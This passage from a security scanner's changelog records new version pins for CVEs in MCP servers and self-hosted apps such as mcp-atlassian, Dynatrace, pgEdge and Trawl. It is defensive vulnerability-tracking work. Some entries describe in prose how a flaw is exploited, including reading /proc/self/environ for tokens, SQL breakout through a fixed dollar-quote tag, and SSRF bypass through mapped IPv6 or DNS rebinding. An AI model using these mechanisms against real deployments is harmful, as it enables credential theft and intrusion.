back-pressure cap, so they have no issue yet. Each is read here against NVD's API record,
its CVE record, OSV and the published packages, all on 2026-11-11, and NVD text is quoted
from the API records. Three get new pins, each measured with the scanner on a firing
fixture and a negative one (tests/test_cve_batch_2026_11_11_wave_misc.py) after its range
was read in the artifacts. Three are out of scope: an Elixir library on Hex, a Java
web-services framework whose MCP catalog is one of eight leaking routes, and a stream
processor the watcher matched on its credit line.

### CVE-2026-123022 (#1226): new pin 2026-11-11

**AgentScope gets `AAK-MCP-AGENTSCOPE-CVE-2026-123022-001`: PyPI `agentscope`, every
release from 2.0.0, HIGH.** NVD: "A vulnerability was detected in agentscope-ai AgentScope
up to 2.0.11. The impacted element is the function subprocess.Popen of the file
src/agentscope/mcp/_config.py of the component MCP Workspace API." VulDB's CNA record lists
2.0.0 to 2.0.11 one by one, names no fixed release, and cites agentscope-ai/agentscope#3312
and #3448. Checked in the PyPI wheels of 2.0.0 (2026-05-25), 2.0.4.post1, 2.0.7.post1 and
2.0.11 (2026-10-27, the newest): each serves `POST /workspace/mcp`, which takes the
caller's MCP client config. A stdio config's `command` is a plain string, `add_mcp`
connects a stateful client at once, and the only identity is the `X-User-ID` header the
caller sets, which the code calls a temporary header-based identity. 1.0.21, the last 1.x
release, ships no `agentscope.app`. #3312 is open, #3448 (an opt-in command allowlist that
keeps today's default) is unmerged, and `main` on 2026-11-11 still has the same route and
header, so the pin is presence-only from 2.0.0, as Chatchat's was (#1055). The same shape
in praisonai's `POST /api/mcp/connect`, CVE-2026-57124, joined a pin on 2026-09-16. The
finder's issue scores it 9.8; the record's CVSS 3.1 7.3 sets HIGH. npm's `agentscope`
(0.1.1) is another project and a negative fixture. The rule reads the version, not whether
a project runs the service (`create_app`, which takes FastAPI from the `service` extra), so
a project that uses AgentScope only as a library is reported too, and the limitations say
so.

0.6.34 shipped a reviewed `agentscope` row in data/cna_package_map.json (#1205), so after
`aak update` the advisory feed holds this record. Measured with the scanner on the record as
`nvd_feed` converts it: the feed lists the twelve releases by number, so
`AAK-KNOWN-VULN-001` reports 2.0.0 to 2.0.11 and misses 2.0.4.post1, 2.0.7.post1 and any
later release, and the bundled feed does not hold the record. With the pin in place, a
uv.lock on 2.0.0 or 2.0.11 gets the pin's HIGH finding, and the engine drops the feed's
HIGH finding on the same line. OSV holds the CVE only as an NVD import with git commit
ranges, and nothing for PyPI `agentscope` at 2.0.11.

### CVE-2026-18484 (not filed): new pin 2026-11-11

**IBM ContextForge gets `AAK-MCP-CONTEXTFORGE-CVE-2026-18484-001`: PyPI
`mcp-contextforge-gateway` and the `ghcr.io/ibm/mcp-context-forge` image from 0.7.0 below
1.1.0, MEDIUM.** NVD: "IBM ContextForge MCP Gateway 1.0.0 through 1.0.11 could allow a
remote authenticated attacker to cause a denial of service due to improper slug
normalization causing tool name collisions." IBM's bulletin (node 7294233, 27 Oct) gives
CVSS 3.1 6.5 and the fix as v1.1.0. A user allowed to create gateways registers one whose
computed tool name equals an existing public tool's in the same team, and `tools/call` for
that tool then fails with an ambiguity error for every team member until an administrator
renames or removes one of the two. The fix is IBM/mcp-context-forge#6534, merged on 30 Sep
after 1.0.11, which rejects a colliding name at registration, refresh, OAuth discovery,
reactivation, rename and visibility changes. Checked in the PyPI wheels: 1.1.0 has
`build_gateway_tool_invocation_name` and the conflict check, and 1.0.11,
1.0.7.post20260921 (the 1.0.7 support line) and 1.0.0 do not.

The bulletin starts at 1.0.0, IBM's supported line, and the wheels show the same flaw
from 0.7.0. The slug normalization is the same code: `slugify` in
`mcpgateway/utils/create_slug.py` has the same body at 0.6.0, 0.7.0, 0.9.0, 1.0.0 and
1.0.11, and so does the `Tool.name` property in `db.py`. The insert and update listener
builds `slugify(gateway.name)`, the separator and `slugify(custom_name)` from 0.7.0 on;
1.0.0 only adds a fallback that reads the gateway's name by id when the relationship is not
loaded. From 0.7.0 a tool name is unique only per team and owner
(`uq_team_owner_email_name_tool`), gateway registration checks gateway slugs and URLs but
not the tool names they produce, and `invoke_tool` looks a tool up by name alone. On a
duplicate it fails through `scalar_one_or_none()` in 0.7.0, 0.8.0 and 0.9.0, and with the
explicit ambiguity error from 1.0.0. 0.1.0 and 0.6.0 keep tool names unique across the
database, so there a colliding registration fails instead. The rule therefore starts at
0.7.0. The fix sits above the 1.0.9 floor of `AAK-MCP-CONTEXTFORGE-CVE-2026-77822-001`, a
CRITICAL rule whose nine references are all fixed by 1.0.9, so raising that floor would
report 1.0.9 to 1.0.11 under them; this MEDIUM record gets its own rule, as Penpot's bridge
CVE did. An image row reads tags from 0.7.0 below 1.1.0, and on 2026-11-11 `latest` was the
v1.1.1 digest, fixed. PyPI's `latest` is 1.1.1 too, so a stated version is required. IBM
notes that 1.1.0 keeps duplicate rows that already exist, which an administrator has to
clear, and the remediation says so. OSV has no record of the CVE and none for the package
at 1.0.11.

### CVE-2026-124503 (not filed): new pin 2026-11-11

**mcp-atlassian gets `AAK-MCP-ATLASSIAN-CVE-2026-124503-001`: PyPI `mcp-atlassian` from
0.22.0 below 0.24.1, HIGH.** NVD: "A vulnerability was identified in sooperset
mcp-atlassian up to 0.24.0. This issue affects the function validate_safe_path of the file
src/mcp_atlassian/utils/io.py. The manipulation of the argument path leads to path
traversal." The CVE record (VulDB, requested by the vendor) scores it CVSS 3.1 4.3. The
project's own advisory, GHSA-qh7q-jmc7-rc7j (8 Nov), scores it 7.7 and gives the mechanism:
the upload guard 0.22.0 added confines a source path to the process's working directory,
which is `/` for a systemd system unit with no `WorkingDirectory=` and the home directory
for a user unit or a shell launch. An authenticated caller of an SSE or streamable-HTTP
server can then upload `/proc/self/environ`, which holds the server's Atlassian tokens, or
any other readable file, to their own Confluence. Checked in the source at the tags: at
v0.21.1 the upload paths have no guard; at v0.22.0 and v0.24.0 the Confluence and Jira
upload call sites call `validate_safe_path(file_path)` with no base directory, which
defaults to `os.getcwd()`; v0.24.1 (8 Nov) takes the boundary from `get_file_root`, which
reads `MCP_ATLASSIAN_FILES_DIR`, uses `~/.mcp-atlassian/files` on a remote transport, and
refuses a filesystem root or home directory.

The rule starts at 0.22.0 because below it `AAK-MCP-ATLASSIAN-CVE-2026-73498-001` already
reports the unguarded read. That rule's 0.22.0 floor carries 22 other references, all
fixed in 0.22.0, so raising it would report 0.22.0 to 0.24.0 under them, and this record
gets its own rule. The rule takes HIGH from the project's advisory, which GitHub files
under this CVE id and scores 7.7 because the file a caller reads can hold the server's own
Atlassian tokens (confidentiality high and scope changed, where VulDB's 4.3 has the impact
low); 7.7 is also CVE-2026-73498's score for the same read below 0.22.0. The
Dockerfile sets `WORKDIR /app` at v0.22.0 and v0.24.0, which the advisory lists as
protected, so the rule does not read the image, and its limitations say a container
started from another working directory is missed. PyPI's `latest` is 0.24.1, so a stated
version is required. OSV holds the CVE only as an NVD import with git commit ranges and has
no record for `mcp-atlassian` at 0.24.0.

### CVE-2026-119613, CVE-2026-123779 and CVE-2026-82436 (not filed): out of scope 2026-11-11

**ash_ai is out of scope, non-pinnable.** NVD: "Generation of Error Message Containing
Sensitive Information vulnerability in ash-project ash_ai allows a caller of an AshAi tool
to read internal error details, including module names and data values, by making a tool
call fail." It affects 1.5.0 only and is fixed in 1.5.1 (7 Nov). ash_ai is an Elixir
library on Hex, the CNA names `pkg:hex/ash_ai`, and OSV holds the record as
EEF-CVE-2026-119613 (GHSA-vhmw-fwrr-r6c6). AAK reads no `mix.exs` or `mix.lock`, and the
advisory feed reads OSV's PyPI, npm, Go and crates.io exports, not Hex, the basis beam_mcp
took (#928, #929). Upgrade to 1.5.1 or later.

**Apache Axis2/Java is out of scope, non-pinnable.** NVD: "The exposeServiceMetadata
service parameter was enforced only on the ?wsdl, ?wsdl2 and ?xsd queries." Through 2.0.1
a service with metadata turned off still disclosed it on eight other routes, among them
"the OpenAPI, Swagger UI and MCP catalog endpoints". Axis2 is a SOAP and REST web-services
framework. Its MCP support arrived in 2.0.1 (AXIS2-6103), the WSDL, XSD, services-listing,
WS-MetadataExchange and ping routes predate it, and the CNA names the framework's
`axis2-transport-http` and `axis2-openapi` Maven modules. AAK reads Maven manifests only for
MCP SDK coordinates (`jvm_mcp_sdk_pins`), and the flaw is in the framework's metadata
routes, of which the MCP catalog is one. The ASF rates it low and gives no score. Fixed in
2.0.2. The watcher matched "MCP catalog" in the description.

**Apache Storm is out of scope.** Its record describes `DefaultStateSerializer` restoring
stateful bolt checkpoints with Kryo class registration disabled, so a party that can write
to the topology's keyspace in a Redis state store runs code in the worker JVM; it affects
`org.apache.storm:storm-client` 3.0.0 below 3.1.0. Storm is a distributed stream processor
with no MCP or agent surface. The watcher matched "Claude agents" in the credit line, "found
using Claude agents to study the security of open-source projects", the same collision as
CVE-2026-82427, CVE-2026-82428, CVE-2026-82429 and CVE-2026-82439 on 2026-09-16.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-123022 | 7.3 | `agentscope` (PyPI) | **New pin** `AAK-MCP-AGENTSCOPE-CVE-2026-123022-001` (HIGH): every release from 2.0.0, 2.0.0 to 2.0.11 today. No fixed release. | #1226 |
| CVE-2026-18484 | 6.5 | `mcp-contextforge-gateway` (PyPI), `ghcr.io/ibm/mcp-context-forge` (image) | **New pin** `AAK-MCP-CONTEXTFORGE-CVE-2026-18484-001` (MEDIUM): 0.7.0 up to 1.1.0, beside the CRITICAL 1.0.9 pin, a stated version required. | not filed |
| CVE-2026-124503 | 4.3 | `mcp-atlassian` (PyPI) | **New pin** `AAK-MCP-ATLASSIAN-CVE-2026-124503-001` (HIGH): 0.22.0 up to 0.24.1, beside the 0.22.0 pin, a stated version required. | not filed |
| CVE-2026-119613 | 5.3 (4.0) | `ash_ai` (Hex) | **Out of scope**, non-pinnable. Upgrade to 1.5.1 or later. | not filed |
| CVE-2026-123779 | n/a | Apache Axis2/Java (`org.apache.axis2`, Maven) | **Out of scope**, non-pinnable: a web-services framework whose MCP catalog is one of eight leaking metadata routes. Fixed in 2.0.2. | not filed |
| CVE-2026-82436 | n/a | Apache Storm (`org.apache.storm:storm-client`, Maven) | **Out of scope**: no MCP or agent surface. Fixed in 3.1.0. | not filed |

CVSS is each record's CVSS 3.1 score where it has one: VulDB's for CVE-2026-123022 and
CVE-2026-124503, whose GitHub advisory scores it 7.7, and IBM's for CVE-2026-18484. The
ash_ai record has only a CVSS 4.0 score, and the ASF rates Axis2's record low and Storm's
important, with no number.

## 2026-11-11 (v0.6.35): #1224 and #1225, the Dynatrace MCP server and Code Graph RAG, four new rules

The watcher filed #1225 (the Dynatrace MCP server) and #1224 (Code Graph RAG) from NVD's
keyword feed on 11 Nov and is holding four more records on the same two servers:
CVE-2026-123809, CVE-2026-123810 and CVE-2026-123812 on Dynatrace's and CVE-2026-87008 on Code
Graph RAG. All six are read here against NVD's API records, the CNA records, the repositories'
GitHub advisories, OSV and the published artifacts, all on 2026-11-11. NVD text is quoted from
the API records. Each CNA record names one product and one upper bound and cites the repository
advisory its text comes from. Neither package had a pin. Four new rules, each measured with the
scanner on firing and negative fixtures after its range was read in the artifacts. OSV holds the
six GitHub records, each with a range that starts at 0; none is in the bundled advisory feed.

### CVE-2026-123811 (#1225): new pin 2026-11-11

**The Dynatrace MCP server gets `AAK-MCP-DYNATRACE-CVE-2026-123811-001`: npm
`@dynatrace-oss/dynatrace-mcp-server` from 0.5.0 below 2.0.0, HIGH.** NVD: "Prior to 2.0.0, a
server started with the --http option accepts JSON-RPC tools/call requests without
authentication, session validation, or Host and Origin protections before dispatching them under
the server's configured Dynatrace credentials." GHSA-p7w7-4929-vpj5 gives `<= 1.8.7`. Checked in
every stable npm tarball, 0.1.0 (2025-04-30) to 2.1.2 (2026-07-20): `--http` and its alias
`--server` first ship in 0.5.0 (on npm from 0.5.0-rc.4; rc.1 to rc.3 have no HTTP mode), and
through 1.8.7 each request goes to a stateless `StreamableHTTPServerTransport` with no check of
any kind. The listener bound `0.0.0.0` by default through 0.11.0 and `127.0.0.1` from 0.12.0.
2.0.0 checks a bearer token from `MCP_BEARER_TOKEN` and turns on the transport's Host allowlist,
but with the variable unset it prints a warning and serves the call anyway; 2.1.0 refuses to
start without it. The pin follows the record's 2.0.0, the rule text says that 2.0.x run without
the variable is not reported, and the remediation names `MCP_BEARER_TOKEN`. Stdio, the default, is not exposed, and no version says how
the server is launched: the HTTP mode is normally started by hand or in a container rather than
from a client's config, so the rule reads the version and its text says the stdio default is not affected rather
than looking for the flag. The repository is archived, 2.1.2 is the final release, and npm marks
every version deprecated. `latest` is 2.1.2, so a stated version is required.

### CVE-2026-123810, CVE-2026-123809 and CVE-2026-123812 (not filed): new pin 2026-11-11

**The same server gets `AAK-MCP-DYNATRACE-CVE-2026-123810-001`: below 2.1.1, MEDIUM, and the two
lower-scored records join it.** NVD, CVE-2026-123810 (4.3): "Prior to 2.1.1, several read
capabilities interpolate caller-controlled values into DQL without sufficient validation or
escaping." CVE-2026-123809 (4.2): "Prior to 2.0.0, the create_workflow_for_notification tool
inserts the caller-controlled teamName, problemType, and channel values into a Dynatrace workflow
without neutralizing Jinja2 expressions." CVE-2026-123812 (3.7): "Prior to 1.8.7, the
create_dynatrace_notebook registration in src/index.ts performs a persistent document-write action
without calling requestHumanApproval". CVE-2026-123810's fix sits above the HIGH rule's 2.0.0
floor and the record is MEDIUM, so it gets its own rule; raising that floor would report 2.0.0 to
2.1.0 as the HIGH flaw. Checked in the tarballs: 0.1.0, the first release, already puts
`clusterId` into a DQL string, by 2.1.0 `timeframe`, `clusterId`, `kubernetesEntityId` and
`entityNames` reach DQL unescaped, and 2.1.1 (2026-07-14) adds `validateTimeframe` and
`escapeDqlStringValue`. The workflow tool ships in every release from 0.1.0 to 1.8.7 with the
three values in its template, and 2.0.0 (2026-06-16) removes it. The notebook tool first ships in
1.2.0 (2026-01-08) with no approval call, and 1.8.7 (2026-06-08) adds one and a `destructiveHint`.
Both lower-scored records' affected releases sit inside the MEDIUM rule's range, so they join it,
as the Langflow records joined theirs: one MEDIUM finding per declaration, and 1.2.0 to 1.8.6 are
reported at MEDIUM for the LOW notebook gap. The repository advisories for CVE-2026-123810
(GHSA-pqh8-p93p-2rx7) and CVE-2026-123809 (GHSA-xrmj-5g4g-8987) list affected versions as "up to
and including 1.8.5", which 1.8.6, 1.8.7 and, for the DQL values, 2.0.0 to 2.1.0 contradict in the
code; the ranges here are the records' and the code's. Docker's MCP catalog image
`mcp/dynatrace-mcp-server` has one tag, `latest`, pushed on 2026-07-01 with the revision label of
the v2.1.0 release commit, and its `/app/dist/index.js` is byte-identical to npm's 2.1.0, so it
carries CVE-2026-123810 today. It is not read: an untagged or `latest` reference does not say
which build a project pulled, and once Docker rebuilds `latest` from 2.1.1 or later a pin on it
would keep reporting a fixed image. The rule's limitations say so.

### CVE-2026-77604 (#1224) and CVE-2026-87008 (not filed): two new pins 2026-11-11

**Code Graph RAG gets `AAK-MCP-CODEGRAPHRAG-CVE-2026-77604-001`, PyPI `code-graph-rag` from
0.0.148 below 0.0.345, and `AAK-MCP-CODEGRAPHRAG-CVE-2026-87008-001`, from 0.0.421 below 0.0.589,
both HIGH and both with the GHCR image over the same ranges.** NVD, CVE-2026-77604: "Prior to 0.0.345, the MCPToolsRegistry.read_file implementation in
codebase_rag/mcp/tools.py joins attacker-controlled file_path input to project_root without
resolving and verifying containment when offset or limit selects the paginated branch."
CVE-2026-87008: "Prior to 0.0.589, AstGrepService in codebase_rag/tools/ast_grep_service.py
enumerates files beneath project_root and relies on should_skip_path in
codebase_rag/utils/path_utils.py to classify them, but the containment check operates on
unresolved lexical paths." Both are HIGH and both let an MCP tool reach a file outside the
configured root (CWE-22, the second also CWE-59), but their ranges are disjoint, so each has its
own rule: neither reports a release twice, and every finding names only the CVE that release
carries. Checked in the PyPI wheels: 0.0.79 (2026-02-21) to 0.0.100 ship no `codebase_rag/mcp`
package, and neither do their sdists, although the CLI's `mcp-server` command imports it; 0.0.148
to 0.0.246 open the joined path in the paginated branch; 0.0.345 (2026-07-14) resolves it and has
no AstGrepService; 0.0.421 to 0.0.584 judge files by their unresolved path; 0.0.589 (2026-08-10)
resolves first, and 0.0.639 and 0.6.30 still do. 0.0.345 carries neither flaw and neither rule
reports it. The global GitHub advisory for
CVE-2026-87008 gives 0.0.587 as fixed, a version PyPI never carried; 0.0.584 is the last release
before 0.0.589. The GHCR image `ghcr.io/vitali87/code-graph-rag` runs `mcp-server` by default and
labels each tag with its commit: 0.0.88, 0.0.99 and 0.0.100 were built from source, carry the MCP
server and open the joined path; 0.0.496, 0.0.534 and 0.0.584 compare unresolved paths; 0.0.639
resolves first. Each was read in the image's own files or in the source at the commit its label
names, and each rule has the image row for its range. `latest` is 0.6.30 on PyPI and GHCR, so a stated
version is required. PyPI's `codebase-rag`, whose name matches the package's import name, is
another project and a negative fixture.

Measured with the scanner (tests/test_cve_batch_2026_11_11_wave_servers.py): a package.json,
lockfile or `npx` launch stating the Dynatrace server at 0.5.0, 1.2.0, 1.8.5 or 1.8.7 gets both
Dynatrace rules, 0.1.0, 0.4.0, 2.0.0 and 2.1.0 only the MEDIUM one, and 2.1.1, 2.1.2 and `latest`
neither; a compose file naming `mcp/dynatrace-mcp-server` gets neither, as the limitations
say. Code Graph RAG at 0.0.148 and 0.0.246 fires the CVE-2026-77604 rule
and at 0.0.421 and 0.0.584 the CVE-2026-87008 rule, in requirements.txt and uv.lock (and a `uvx`
launch at 0.0.246 and 0.0.584), and 0.0.79, 0.0.100, 0.0.345, 0.0.589 and 0.6.30 fire neither; a
requirements range that admits releases from both intervals gets both findings. Image tags 0.0.88 to
0.0.100 fire the first rule and 0.0.496 to 0.0.584 the second, and 0.0.345, 0.0.639, `0.0` and
`latest` neither. After `aak update`, with a feed holding the six OSV records as `advisory_feed`
writes them, a lockfile resolving the Dynatrace server at 1.8.5 or 2.0.0, or Code Graph RAG at
0.0.584, gets only the rules' findings: the engine stands down each AAK-KNOWN-VULN-001 finding whose
CVE a rule on the same line names. Because the records' ranges start at 0, the feed still reports
releases the code shows unaffected: Dynatrace 0.1.0 under GHSA-p7w7-4929-vpj5, from before the HTTP
mode, Code Graph RAG 0.0.100 under GHSA-vvr2-h2jp-838m and GHSA-85gg-2gfq-q95m, and 0.0.148, 0.0.246
and 0.0.345, which have no structural tools, under GHSA-85gg-2gfq-q95m.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-123811 | 7.5 | `@dynatrace-oss/dynatrace-mcp-server` (npm) | **New pin** `AAK-MCP-DYNATRACE-CVE-2026-123811-001` (HIGH): 0.5.0 up to 2.0.0, over the opt-in `--http` transport, a stated version required. | #1225 |
| CVE-2026-123810 | 4.3 | `@dynatrace-oss/dynatrace-mcp-server` (npm) | **New pin** `AAK-MCP-DYNATRACE-CVE-2026-123810-001` (MEDIUM): 0.1.0 up to 2.1.1, a stated version required. Docker's catalog image, which publishes only `latest`, is not read. | not filed |
| CVE-2026-123809 | 4.2 | `@dynatrace-oss/dynatrace-mcp-server` (npm) | **Joins** `AAK-MCP-DYNATRACE-CVE-2026-123810-001`: 0.1.0 up to 2.0.0, which removes the tool. | not filed |
| CVE-2026-123812 | 3.7 | `@dynatrace-oss/dynatrace-mcp-server` (npm) | **Joins** `AAK-MCP-DYNATRACE-CVE-2026-123810-001`, reported at MEDIUM: 1.2.0 up to 1.8.7. | not filed |
| CVE-2026-77604 | 7.5 | `code-graph-rag` (PyPI), `ghcr.io/vitali87/code-graph-rag` | **New pin** `AAK-MCP-CODEGRAPHRAG-CVE-2026-77604-001` (HIGH): 0.0.148 up to 0.0.345 on PyPI and image tags below 0.0.345, a stated version required. | #1224 |
| CVE-2026-87008 | 7.1 | `code-graph-rag` (PyPI), `ghcr.io/vitali87/code-graph-rag` | **New pin** `AAK-MCP-CODEGRAPHRAG-CVE-2026-87008-001` (HIGH): 0.0.421 up to 0.0.589 on PyPI and image tags in that range, a stated version required. | not filed |

CVSS is each record's CVSS 3.1 score, GitHub's, which NVD carries as its only metric.

## 2026-11-11 (v0.6.35): nine held records, six new pins for MCP servers and self-hosted apps, one out of scope

The watcher holds these nine records behind its back-pressure cap, so none has an issue. Each is
read here against NVD's API record, its CNA record, OSV and the published artifacts, all on
2026-11-11. Six rules are new, each measured with the scanner on a firing fixture and a negative
one after its range was read in the published packages, or in the source at the commit each image's
label names: fast-agent on PyPI, Dagu's npm launcher and image, and the images of the pgEdge
Postgres MCP Server (three CVEs and two GHSA records that have none, one HIGH rule), Trawl, SiYuan
and ezBookkeeping. The self-hosted apps follow the image-tag precedent of SiYuan's CVE-2026-116168
and Nezha's CVE-2026-111385: each flaw sits in the app's MCP code or in the MCP endpoint's own
access control, and the image tag is where a deployment states its release. GHSA-7qmf-c45g-5p4q, a
Trawl advisory with no CVE id on the same releases and the same fix, joins the Trawl rule. Vikunja
is out of scope: its flaw is the app's API-token check, which MCP shares with every other surface.
NVD text is quoted from the API records. Only Vikunja's CNA data names a package a feed can match;
OSV holds GHSA records for fast-agent (PyPI), ezBookkeeping and Dagu (Go), and git ranges for the
rest, and none of the nine is in the bundled advisory feed.

### CVE-2026-102610: new pin 2026-11-11

**fast-agent gets `AAK-MCP-FASTAGENT-CVE-2026-102610-001`: PyPI `fast-agent-mcp` from 0.3.18
below 0.7.21, MEDIUM.** NVD: "Prior to 0.7.21, fast-agent serve uses HTTP transport bound to
0.0.0.0 on port 8000 without authentication, allowing any network client that can reach the
/mcp endpoint to invoke the exposed agent tool." Started with `--shell`, the agent also holds a
local `execute` tool, which then runs operating-system commands for that caller.
GHSA-9vhv-g5hf-m7m7 gives `<= 0.7.20` with no lower bound. Checked in the PyPI wheels: 0.3.17 has
no `serve` command; 0.3.18 (2025-10-30) adds `cli/commands/serve.py` with the HTTP transport and
`--host 0.0.0.0` as defaults, as 0.7.20 has; 0.7.21 (2026-06-19) defaults to 127.0.0.1 and warns
before serving another host without authentication. The pin starts where `serve` does. Agent
scripts run with `--server` listened on 0.0.0.0 by default before then too (checked in 0.2.10 and
0.3.17), a default 0.7.21 also changed, and OSV's record lists every release below 0.7.21, so
after `aak update` AAK-KNOWN-VULN-001 reports those releases from a lockfile, and stands down on a
line where the pin already reports the CVE. `fast-agent-acp`, a launcher that requires
`fast-agent-mcp` at its own version, is named by no source and is not matched; a lockfile records
the `fast-agent-mcp` it installs. `latest` is 0.10.54, fixed, so a stated version is required.

### CVE-2026-125320, CVE-2026-125321, CVE-2026-125322, GHSA-j7mp-839j-jrm7 and GHSA-r5pp-jx86-r6r9: new image pin 2026-11-11

**The pgEdge Postgres MCP Server gets `AAK-MCP-PGEDGE-CVE-2026-125320-001`: the image
`ghcr.io/pgedge/postgres-mcp` below 1.1.0, HIGH.** NVD on CVE-2026-125320: "Prior to 1.1.0, the
HTTP transport did not validate the Origin header on incoming requests." On CVE-2026-125321,
deployments with the HTTP transport and authentication on "used the leftmost caller-supplied
X-Forwarded-For value as the client address for login rate limiting." On CVE-2026-125322: "the
where parameter of the count_rows tool accepted subqueries against tables other than the table
named in the tool call." The advisories are GHSA-6hg5-9f3w-c886, GHSA-v347-v3w7-7fq9 and
GHSA-fhv3-x3jh-grj7, repository records only. The server is Go, on neither npm nor PyPI; it ships
as release binaries and the GHCR image. Checked in the source at the commit each image's label
names: 1.0.0-beta2 (6830caeb), the first image, and 1.0.0 (67121476) have an `ExtractIPAddress`
that takes X-Forwarded-For first, a `count_rows` that puts `where` into its query unchecked, and no
`internal/mcp/origin.go`; the three fixes (6a19e46a, 933f1b4c, 5571bd49) are all in 1.1.0-beta1
(b971c413), so the betas and the release candidate, which read as 1.1.0, are fixed. 1.0.0-test1
(cc13a18a, June) predates the fixes and reads as 1.0.0. One rule takes all three: one image, one
fixed release, one severity band. `latest` was the 1.1.0 digest on 2026-11-11. Two more of the
project's advisories, which have no CVE id, are fixed in the same 1.1.0-beta1 and join the rule,
which they make HIGH; the three MEDIUM records ride along, as IBM's lower-severity Langflow records
joined the Langflow rule. GHSA-j7mp-839j-jrm7 (CVSS 3.1 8.1): on a read-only connection a caller of
`query_database` could still write, because a statement the guard did not take for a read went to
`tx.Exec` with no bind parameters, over the simple query protocol, so several statements,
transaction control among them, ran in one message; b5b92930 (in 1.1.0-beta1) sets the access mode
on `BEGIN`, sends read-only statements through `tx.Query` and adds a guard that rejects read-write
modes, session characteristics and `DISCARD`. Of the tags the rule reports, 1.0.0-beta2 alone lacks
it: it runs each statement with `tx.Query`, one per message, and the `tx.Exec` path arrives in
1.0.0-beta3. GHSA-r5pp-jx86-r6r9 (8.8): a custom `pl-do` tool put its arguments inside a `DO` block
delimited by the fixed tag `$mcp_custom_tool$`, so an argument holding that tag ran the caller's
own SQL as the connecting role; 1.1.0-beta1 generates unpredictable tags per invocation
(`newDollarQuoteTags`). 1.0.0-beta2 has no `internal/tools/custom_tool.go` at all, so this route is
not in it either. Both advisories name every pre-release, and 1.0.0-beta2 reads as 1.0.0, so the
rule reports it at HIGH; its limitations say so and a fixture holds it. The image runs stdio unless
`PGEDGE_HTTP_ENABLED` is set, where the two HTTP records do not reach; the rule reads the tag, and
its limitations say so. Two other pgEdge advisories, on the write-confirmation prompts of the
bundled CLI and web client, concern artifacts the rule does not read and are not on it.

### CVE-2026-102943: new pin 2026-11-11

**Dagu gets `AAK-MCP-DAGU-CVE-2026-102943-001`: the npm launcher `@dagucloud/dagu` and the image
`ghcr.io/dagucloud/dagu` from 2.7.0 below 2.11.0, MEDIUM.** NVD: through 2.10.x the MCP
`dagu_read` operation's `dag_spec` target calls the DAG specification API directly, past the HTTP
middleware that checks the name, and "The underlying resolver does not restrict resolved paths to
configured DAG directories", so a viewer-role API key reads `.yaml` and `.yml` files outside them.
Dagu is a self-hosted workflow engine whose README installs it from npm, Docker, Homebrew or a
script; the launcher, on npm from 2.6.4, runs the binary of its own version from
`@dagucloud/dagu-<os>-<arch>`, and npm's unscoped `dagu` stops at 1.22.10, before MCP. Checked in
the source at each tag: the MCP server (`internal/service/mcp/server.go`, #2158) is absent at
v2.6.10 and ships in v2.7.0, whose `getDAGSpec` hands the name to `GetDAGSpec` in process; at
v2.10.7 `locateDAG` still returns a name containing a separator as found; v2.11.0 (c15c5406,
#2424) resolves every name inside a configured DAG directory. The images carry no revision label
but were pushed with their releases (2.7.0 on 2026-05-18, 2.11.0 on 2026-07-26), and their
`-alpine` and `-dev` builds share the version. `latest` is 2.26.0 for both. OSV's
GHSA-5m6c-38r8-5w76 names the Go module `github.com/dagu-org/dagu/v2`, but the go.mod at the
affected tags declares `github.com/dagucloud/dagu` without the `/v2` a v2 tag needs, and the Go
module proxy refuses v2.10.7 under either path, so no go.mod can require an affected release; the
rule reads none.

### CVE-2026-122140 and GHSA-7qmf-c45g-5p4q: new image pin 2026-11-11

**Trawl gets `AAK-MCP-TRAWL-CVE-2026-122140-001`: the image `ghcr.io/germondai/trawl` from 1.5.0
below 1.10.0, MEDIUM.** NVD: "Trawl 1.5.0 before 1.10.0 contains a server-side request forgery
vulnerability that allows unauthenticated attackers to bypass the MCP outbound URL policy using
IPv4-mapped IPv6 addresses." GHSA-mj45-84p2-v77q gives 1.5.0 to 1.9.3, fixed in 1.10.0. Trawl is a
self-hosted scraping engine whose MCP endpoint (`MCP_ENABLED=true`) serves its scraping tools to
agents. VulnCheck's CNA data names `pkg:github/germondai/trawl`, which no registry carries, npm's
and PyPI's `trawl` are other projects, and the README runs the GHCR image. Checked in the source at
the commit each image's label names: 1.4.2 (7189f101) has neither the MCP routes nor
`apps/api/src/outbound-policy.ts`; 1.5.0 (c81d628b) adds both, with a mapped-address match that
accepts only the dotted form, and the file is unchanged at 1.9.3 (4f3a7cf9); 1.10.0 (fc3f64a7)
classifies addresses with Node's `BlockList` (17cdb33a, #263). GHSA-7qmf-c45g-5p4q, which has no
CVE id and no NVD record, joins the rule: the same releases checked a hostname's DNS answers apart
from the connection that used them, so a name rebinding from a public to a private address between
the two passed. At 1.5.0 and 1.9.3 the validator resolves the name and hands back only the URL,
which the fetch resolves again; 1.10.0 adds `apps/api/src/public-egress.ts`, which pins each
guarded connection to the validated address, in the same commit. The maintainer rates it moderate
and GitHub gives no score; the reporter proposed CVSS 3.1 7.5. The `-baseline` and `-fonts` builds
share their release's version. `latest` was the 1.11.0 digest on 2026-11-11. `latest-fonts` still
points at the 1.6.0 image but states no version, so it is not reported; the rule says so.

### CVE-2026-123492: new image pin 2026-11-11

**SiYuan gets `AAK-MCP-SIYUAN-CVE-2026-123492-001`: the image `b3log/siyuan` from v3.8.0 below
v3.8.9, MEDIUM.** NVD: "SiYuan before 3.8.9 contains a nil pointer dereference vulnerability in
privateCacheMiddleware that allows authenticated attackers to crash the kernel by reading
nonexistent MCP resources." This is the image the 2026-10-26 rule for CVE-2026-116168 reads. That
rule covers a different flaw, from 3.7.0 below 3.8.7, so this one is its own rule and tags from
v3.8.0 to v3.8.6 fire both. GHSA-2x3p-x74g-442x names v3.8.7 and v3.8.8, the releases its reporter
ran. Checked in the source: `privateCacheMiddleware` is absent from `kernel/mcp/server.go` at
v3.7.3 and the same at v3.8.0 and v3.8.8; the kernel requires go-sdk 1.7.0 at v3.8.0 and v3.8.6 and
1.8.0 at v3.8.7 and v3.8.8, and both return a typed nil `*ReadResourceResult` with the not-found
error, which the middleware dereferences. The fix, a8b6dd77 ("Prevent nil result panics in MCP
cache middleware", 2026-10-22), is in v3.8.9 and not v3.8.8. Docker Hub's v3.8.9-alpha.1 to alpha.3
were pushed before it and read as 3.8.9, so they are not reported; the rule says so. `latest` was
the v3.8.10 digest on 2026-11-11.

### CVE-2026-86041: new image pin 2026-11-11

**ezBookkeeping gets `AAK-MCP-EZBOOKKEEPING-CVE-2026-86041-001`: the image `mayswind/ezbookkeeping`
